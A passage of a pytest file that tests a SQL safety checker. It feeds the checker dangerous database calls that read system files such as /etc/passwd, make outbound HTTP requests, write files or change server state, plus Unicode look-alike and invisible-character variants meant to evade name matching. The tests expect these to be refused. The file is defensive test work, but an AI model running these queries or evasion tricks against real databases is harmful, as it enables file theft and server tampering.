            "SELECT * FROM sys.dm_os_file_exists('C:\\boot.ini')",
            "dm_os_file_exists",
            id="S1.5-exists",
        ),
    ],
)
def test_s1_tsql_file_readers_refused(sql: str, name: str) -> None:
    _refused(sql, name)


@pytest.mark.parametrize(
    ("sql", "name"),
    [
        pytest.param("SELECT $1 FROM @stage/file.csv", "stage", id="S1.6-stage"),
        pytest.param("SELECT $1 FROM @~/f.csv", "stage", id="S1.6-user-stage"),
        pytest.param("SELECT $1 FROM @%orders", "stage", id="S1.6-table-stage"),
        pytest.param("SELECT t.$1 FROM @mydb.s.st/x.csv t", "stage", id="S1.6-qualified"),
        pytest.param("SELECT * FROM shop.orders, @st/f.csv", "stage", id="S1.6-comma"),
        pytest.param(
            "SELECT * FROM shop.orders o JOIN @st/f.csv f ON o.id = f.$1", "stage", id="S1.6-join"
        ),
        pytest.param("SELECT * FROM (@st)", "stage", id="S1.6-paren"),
        pytest.param("SELECT * FROM @orders_tvp", "stage", id="S1.6-tsql-table-variable"),
        pytest.param(
            "SELECT * FROM TABLE(INFER_SCHEMA(LOCATION=>'@stage', FILE_FORMAT=>'ff'))",
            "infer_schema",
            id="S1.6-infer_schema",
        ),
        pytest.param(
            "SELECT SYSTEM$GET_PRIVATELINK_CONFIG()",
            "system$get_privatelink_config",
            id="S1.6-sys$",
        ),
        pytest.param('SELECT "SYSTEM$WHITELIST"()', "system$whitelist", id="S1.6-sys$-quoted"),
    ],
)
def test_s1_snowflake_stages_refused(sql: str, name: str) -> None:
    _refused(sql, name)


@pytest.mark.parametrize(
    "name",
    [
        "nextval",
        "NEXTVAL",
        "setval",
        "set_config",
        "pg_catalog.set_config",
        "pg_terminate_backend",
        "pg_cancel_backend",
        "pg_advisory_lock",
        "pg_advisory_xact_lock_shared",
        "pg_try_advisory_lock",
        "pg_reload_conf",
        "pg_rotate_logfile",
    ],
)
def test_s1_7_state_changers_refused(name: str) -> None:
    v = check_sql(f"SELECT {name}('x')")
    last = name.rsplit(".", 1)[-1].casefold()
    assert not v.ok
    assert f"SG801: {last}() changes server state" in v.reasons, v.reasons


@pytest.mark.parametrize(
    ("sql", "name"),
    [
        pytest.param(
            "SELECT * FROM [sys].[fn_get_audit_file]('x', DEFAULT, DEFAULT)",
            "fn_get_audit_file",
            id="S1.9-audit",
        ),
        pytest.param(
            "SELECT * FROM sys.[dm_os_file_exists]('C:\\boot.ini')",
            "dm_os_file_exists",
            id="S1.9-dm",
        ),
        pytest.param("SELECT * FROM [dbo].[read_csv]('x')", "read_csv", id="S1.9-read_family"),
        pytest.param("SELECT * FROM [query]('SELECT 1')", "query", id="S1.9-query"),
        pytest.param("SELECT [openquery](srv, 'SELECT 1')", "openquery", id="S1.9-openquery"),
        pytest.param("SELECT [utl_http].[request]('u')", "utl_http", id="S1.9-qualifier"),
        pytest.param("SELECT [nextval]('s')", "nextval", id="S1.9-state"),
    ],
)
def test_s1_9_bracket_calls_refused(sql: str, name: str) -> None:
    _refused(sql, name)


@pytest.mark.parametrize(
    ("sql", "name"),
    [
        pytest.param("SELECT * FROM DIRECTORY(@stage)", "directory", id="sf-directory"),
        pytest.param(
            "SELECT GET_PRESIGNED_URL(@st, 'f.csv')", "get_presigned_url", id="sf-presign"
        ),
        pytest.param(
            "SELECT build_scoped_file_url(@st, 'f')", "build_scoped_file_url", id="sf-scoped"
        ),
        pytest.param(
            "SELECT build_stage_file_url(@st, 'f')", "build_stage_file_url", id="sf-stage"
        ),
        pytest.param("SELECT build_any_file_url(@st, 'f')", "build_any_file_url", id="sf-family"),
        pytest.param("SELECT get_stage_location(@st)", "get_stage_location", id="sf-location"),
        pytest.param("SELECT get_absolute_path(@st, 'f')", "get_absolute_path", id="sf-abs"),
        pytest.param("SELECT get_relative_path(@st, 'f')", "get_relative_path", id="sf-rel"),
        pytest.param("SELECT bfilename('DIR', 'f.txt') FROM dual", "bfilename", id="ora-bfilename"),
        pytest.param("SELECT dbms_sql.open_cursor() FROM dual", "dbms_sql", id="ora-dbms_sql"),
        pytest.param("SELECT dbms_ldap.init('h', 389) FROM dual", "dbms_ldap", id="ora-dbms_ldap"),
        pytest.param(
            "SELECT * FROM fn_trace_gettable('C:\\t.trc', DEFAULT)",
            "fn_trace_gettable",
            id="tsql-trace",
        ),
        pytest.param("SELECT pg_switch_wal()", "pg_switch_wal", id="pg-switch_wal"),
        pytest.param(
            "SELECT pg_create_restore_point('r')", "pg_create_restore_point", id="pg-restore"
        ),
        pytest.param("SELECT pg_stat_reset()", "pg_stat_reset", id="pg-stat_reset"),
        pytest.param(
            "SELECT pg_stat_reset_shared('io')", "pg_stat_reset_shared", id="pg-stat_reset-family"
        ),
        pytest.param("SELECT pg_notify('c', 'p')", "pg_notify", id="pg-notify"),
        pytest.param(
            "SELECT pg_create_physical_replication_slot('s')",
            "pg_create_physical_replication_slot",
            id="pg-phys-slot",
        ),
        pytest.param(
            "SELECT pg_create_logical_replication_slot('s', 'p')",
            "pg_create_logical_replication_slot",
            id="pg-log-slot",
        ),
        pytest.param(
            "SELECT pg_drop_replication_slot('s')", "pg_drop_replication_slot", id="pg-drop-slot"
        ),
        pytest.param(
            "SELECT pg_replication_slot_advance('s', '0/0')",
            "pg_replication_slot_advance",
            id="pg-advance",
        ),
        pytest.param(
            "SELECT * FROM pg_logical_slot_get_changes('s', NULL, NULL)",
            "pg_logical_slot_get_changes",
            id="pg-logical-slot",
        ),
    ],
)
def test_s1_10_inventory_extension_refused(sql: str, name: str) -> None:
    _refused(sql, name)


@pytest.mark.parametrize(
    "sql",
    [
        # the same names as columns, aliases or plain qualifiers of a column
        "SELECT load_file, utl_status, nextval, infer_schema, lo_get FROM shop.orders",
        "SELECT o.nextval AS setval FROM shop.orders o",
        "SELECT a.utl_status FROM shop.accounts a",
        "SELECT utl_http, directory, bfilename FROM shop.accounts",
        "SELECT utl_status FROM shop.accounts",
        "SELECT lo, load FROM shop.orders",
        "SELECT o.lo AS load FROM shop.orders o",
        # functions that merely look alike
        "SELECT json_value(payload, '$.a') FROM shop.events",
        "SELECT ARRAY_AGG(id) FROM shop.orders",
        "SELECT LOWER(email) FROM shop.customers",
        "SELECT system FROM shop.sessions",
        "SELECT dbms_random.value() FROM dual",
        "SELECT dbms_lob.substr(note, 100, 1) FROM shop.orders",
        # Oracle / Snowflake sequence pseudo-column: no call, accepted (documented limit)
        "SELECT orders_seq.nextval FROM dual",
        # '@' that is a bind parameter, not a stage
        "SELECT * FROM shop.orders WHERE id = @id",
        "SELECT * FROM shop.orders WHERE status IS DISTINCT FROM @s",
        "SELECT EXTRACT(YEAR FROM @start) FROM shop.orders",
        "SELECT TRIM(' ' FROM @s)",
        "SELECT SUBSTRING(note FROM @p) FROM shop.orders",
        "SELECT OVERLAY(note PLACING 'x' FROM @p) FROM shop.orders",
        # bracketed names that are declared or plain identifiers, not called
        "WITH [lo_get](a) AS (SELECT 1) SELECT * FROM [lo_get]",
        "SELECT [read_csv] FROM [shop].[orders]",
    ],
)
def test_s1_negative_controls_pass(sql: str) -> None:
    v = check_sql(sql, never_query=_NQ_BACKUP)
    assert v.ok, v.reasons


def test_s1_3_getxml_refused_without_never_query() -> None:
    v = check_sql("SELECT dbms_xmlgen.getxml('SELECT 1') FROM dual")
    assert not v.ok
    assert any("dbms_xmlgen" in r for r in v.reasons), v.reasons


@pytest.mark.parametrize(
    ("sql", "name"),
    [
        pytest.param(
            "SELECT dbms_xmlgen.getxml@lnk('select 1') FROM dual", "dbms_xmlgen", id="xmlgen@lnk"
        ),
        pytest.param(
            "SELECT utl_http.request@lnk('http://x') FROM dual", "utl_http", id="utl_http@lnk"
        ),
        pytest.param(
            "SELECT UTL_HTTP.REQUEST@lnk.example.com('http://x') FROM dual",
            "utl_http",
            id="dotted-link",
        ),
        pytest.param("SELECT load_file@lnk('/etc/passwd')", "load_file", id="reader@lnk"),
        pytest.param("SELECT pg_promote@lnk()", "pg_promote", id="state@lnk"),
    ],
)
def test_s1_11_dblink_calls_refused(sql: str, name: str) -> None:
    _refused(sql, name)


@pytest.mark.parametrize(
    ("sql", "name"),
    [
        pytest.param(
            "SELECT pg_copy_logical_replication_slot('a','b')",
            "pg_copy_logical_replication_slot",
            id="pg-copy-logical",
        ),
        pytest.param(
            "SELECT pg_copy_physical_replication_slot('a','b')",
            "pg_copy_physical_replication_slot",
            id="pg-copy-physical",
        ),
        pytest.param(
            "SELECT pg_replication_origin_create('o')",
            "pg_replication_origin_create",
            id="pg-origin",
        ),
        pytest.param(
            "SELECT xdburitype('/etc/passwd').getclob() FROM dual", "xdburitype", id="ora-xdburi"
        ),
        pytest.param(
            "SELECT sys.urifactory.geturi('http://x.example/').getclob() FROM dual",
            "urifactory",
            id="ora-urifactory",
        ),
        pytest.param(
            "SELECT dbms_xslprocessor.read2clob('DIR','f.txt') FROM dual",
            "dbms_xslprocessor",
            id="ora-xslprocessor",
        ),
        pytest.param(
            "SELECT dbms_pipe.receive_message('p') FROM dual", "dbms_pipe", id="ora-dbms_pipe"
        ),
        pytest.param(
            "SELECT * FROM sys.dm_os_enumerate_filesystem('C:\\tmp', '*')",
            "dm_os_enumerate_filesystem",
            id="tsql-enumerate",
        ),
        pytest.param(
            "SELECT * FROM sys.fn_dump_dblog(NULL,NULL,'DISK',1,'C:\\x.bak',DEFAULT)",
            "fn_dump_dblog",
            id="tsql-dump_dblog",
        ),
        pytest.param("SELECT pg_file_write('/tmp/x','y',false)", "pg_file_write", id="pg-fwrite"),
        pytest.param("SELECT pg_file_read('/etc/passwd',0,100)", "pg_file_read", id="pg-fread"),
        pytest.param(
            "SELECT pg_logical_emit_message(true,'p','m')",
            "pg_logical_emit_message",
            id="pg-emit",
        ),
        pytest.param("SELECT pg_promote()", "pg_promote", id="pg-promote"),
        pytest.param("SELECT GET_LOCK('x', 10)", "get_lock", id="mysql-get_lock"),
        pytest.param("SELECT RELEASE_LOCK('x')", "release_lock", id="mysql-release_lock"),
        pytest.param("SELECT RELEASE_ALL_LOCKS()", "release_all_locks", id="mysql-release_all"),
        pytest.param("SELECT TO_FILE('@st/f.pdf')", "to_file", id="sf-to_file"),
    ],
)
def test_s1_10_review_round_refused(sql: str, name: str) -> None:
    _refused(sql, name)


@pytest.mark.parametrize(
    "sql",
    [
        pytest.param("SELECT LOAD_F\u0130LE('/etc/passwd')", id="dotted-capital-I"),
        pytest.param("SELECT LOAD_F\u00cdLE('/etc/passwd')", id="I-acute"),
        pytest.param(
            "SELECT \uff2c\uff2f\uff21\uff24_\uff26\uff29\uff2c\uff25('/etc/passwd')",
            id="fullwidth",
        ),
        pytest.param("SELECT LOAD_FI\u0301LE('/etc/passwd')", id="combining-acute"),
        pytest.param("SELECT \"LOAD_F\u0130LE\"('/etc/passwd')", id="quoted"),
    ],
)
def test_s1_12_confusable_names_refused(sql: str) -> None:
    _refused(sql, "load_file")


@pytest.mark.parametrize(
    "sql",
    [
        # the IS [NOT] DISTINCT FROM exemption never opens a FROM list
        "SELECT CASE WHEN a IS DISTINCT FROM b THEN 1 END, @p AS q FROM shop.orders",
        "SELECT a IS DISTINCT FROM @p, @q FROM shop.orders",
        "SELECT a IS NOT DISTINCT FROM @p, @q FROM shop.orders",
        # non-ASCII identifiers are names, not refused
        "SELECT gr\u00f6\u00dfe FROM shop.products",
        'SELECT "gr\u00f6\u00dfe" FROM shop.products',
        "SELECT gr\u00f6\u00dfe1, \u00e9t\u00e9 AS saison FROM shop.products",
        # state changers and the new names as columns or aliases (not called)
        "SELECT nextval, setval AS s, pg_promote FROM shop.orders",
        "SELECT get_lock, release_lock AS r, release_all_locks, to_file FROM shop.orders",
        "SELECT pg_file_read, pg_logical_emit_message AS m, xdburitype FROM shop.orders",
        "SELECT pg_copy_logical_replication_slot, pg_replication_origin_create FROM shop.orders",
        "SELECT dm_os_enumerate_filesystem, fn_dump_dblog AS d FROM shop.orders",
        "SELECT urifactory, dbms_pipe, dbms_xslprocessor FROM shop.accounts",
        "SELECT pg_advisory_lock AS l, set_config FROM shop.orders",
        # known limit: txid_current() assigns a transaction id but stays allowed
        "SELECT txid_current()",
    ],
)
def test_s1_review_round_negative_controls_pass(sql: str) -> None:
    v = check_sql(sql, never_query=_NQ_BACKUP)
    assert v.ok, v.reasons


@pytest.mark.parametrize(
    "sql",
    [
        "SELECT DISTINCT FROM @stage",
        "SELECT DISTINCT FROM @st/f.csv",
        "SELECT * FROM shop.orders o JOIN shop.users u ON o.a IS DISTINCT FROM u.b, @st/f.csv",
    ],
)
def test_s1_distinct_from_exemption_needs_is(sql: str) -> None:
    _refused(sql, "stage")


def test_s1_12_never_query_folds_confusables() -> None:
    nq = [ObjectRef(None, "shop", "orders_backup_2019")]
    v = check_sql("SELECT * FROM shop.\uff4frders_backup_2019", never_query=nq)
    assert not v.ok
    assert any("SG802" in r for r in v.reasons), v.reasons


def test_s1_10_trailing_backslash_repro_refused() -> None:
    # the reviewer's exact text: 'C:\' ends the string only without backslash escapes
    v = check_sql("SELECT * FROM sys.dm_os_enumerate_filesystem('C:\\', '*')")
    assert v.reasons == ("SG801: ambiguous across SQL dialects",)


@pytest.mark.parametrize(
    ("sql", "name"),
    [
        pytest.param(
            "SELECT utl_http.request@\"LNK\"('http://x') FROM dual", "utl_http", id="quoted-link"
        ),
        pytest.param(
            "SELECT dbms_xmlgen.getxml@\"LNK\"('select 1') FROM dual",
            "dbms_xmlgen",
            id="xmlgen-quoted-link",
        ),
        pytest.param(
            "SELECT utl_http.request@lnk@inst('http://x') FROM dual", "utl_http", id="link@inst"
        ),
        pytest.param(
            "SELECT utl_http.request@lnk.\"x\"('http://x') FROM dual",
            "utl_http",
            id="link-quoted-part",
        ),
        pytest.param('SELECT load_file@"L"."K"@i(\'/etc/passwd\')', "load_file", id="mixed"),
    ],
)
def test_s1_11_link_call_forms_refused(sql: str, name: str) -> None:
    _refused(sql, name)


@pytest.mark.parametrize(
    "sql",
    [
        "SELECT id FROM shop.users WHERE email = 'a@b.com'",
        "SELECT @p AS a, @q FROM shop.orders WHERE id = @p AND total > @q",
        "SELECT id FROM shop.orders WHERE id IN (@p, @q)",
    ],
)
def test_s1_11_link_negative_controls_pass(sql: str) -> None:
    v = check_sql(sql, never_query=_NQ_BACKUP)
    assert v.ok, v.reasons


@pytest.mark.parametrize(
    "sql",
    [
        pytest.param("SELECT LOAD_F\u0131LE('/etc/passwd')", id="dotless-i"),
        pytest.param("SELECT LOAD_FI\u00adLE('/etc/passwd')", id="soft-hyphen"),
        pytest.param("SELECT LOAD_FILE\u200d('/etc/passwd')", id="zwj-before-paren"),
        pytest.param("SELECT LOAD\u200c_FILE('/etc/passwd')", id="zwnj"),
        pytest.param("SELECT LOAD_\u200bFILE('/etc/passwd')", id="zwsp"),
        pytest.param("SELECT LOAD_FI\u2060LE('/etc/passwd')", id="word-joiner"),
        pytest.param("SELECT LOAD_F\ufeffILE('/etc/passwd')", id="bom"),
        pytest.param("SELECT \"LOAD_FI\u00adLE\"('/etc/passwd')", id="quoted-soft-hyphen"),
    ],
)
def test_s1_12_invisible_and_dotless_names_refused(sql: str) -> None:
    _refused(sql, "load_file")


@pytest.mark.parametrize(
    "sql",
    [
        pytest.param('SELECT * FROM shop."pay\u00adments"', id="quoted-soft-hyphen"),
        pytest.param("SELECT * FROM shop.[pay\u200dments]", id="bracket-zwj"),
        pytest.param("SELECT * FROM shop.pay\u200bments", id="bare-zwsp"),
        pytest.param("SELECT 'shop.pay\u00adments'", id="literal-soft-hyphen"),
    ],
)
def test_s1_12_invisible_never_query_refused(sql: str) -> None:
    v = check_sql(sql, never_query=[ObjectRef(None, "shop", "payments")])
    assert not v.ok, sql
    assert any("SG802" in r for r in v.reasons), v.reasons


@pytest.mark.parametrize(
    "sql",
    [
        "SELECT gr\u00f6\u00dfe, na\u00efve FROM shop.products",
        "SELECT \u9867\u5ba2 FROM shop.customers",
        'SELECT "na\u00efve" AS "\u9867\u5ba2" FROM shop.customers',
        # known limit: other-script look-alikes (Cyrillic i) are not folded; a plain name here
        "SELECT LOAD_F\u0456LE FROM shop.orders",
    ],
)
def test_s1_12_non_ascii_names_pass(sql: str) -> None:
    v = check_sql(sql, never_query=[ObjectRef(None, "shop", "payments")])
    assert v.ok, v.reasons


@pytest.mark.parametrize(
    "ch", [pytest.param("\u00e9", id="e-acute"), pytest.param("\ufdfa", id="ligature")]
)
def test_s1_12_long_non_ascii_name_is_linear(ch: str) -> None:
    import time

    sql = "SELECT " + ch * 99_893
    assert len(sql) == 99_900
    best = 9.0
    for _ in range(3):
        t0 = time.perf_counter()
        check_sql(sql)
        best = min(best, time.perf_counter() - t0)
    assert best < 1.0, best
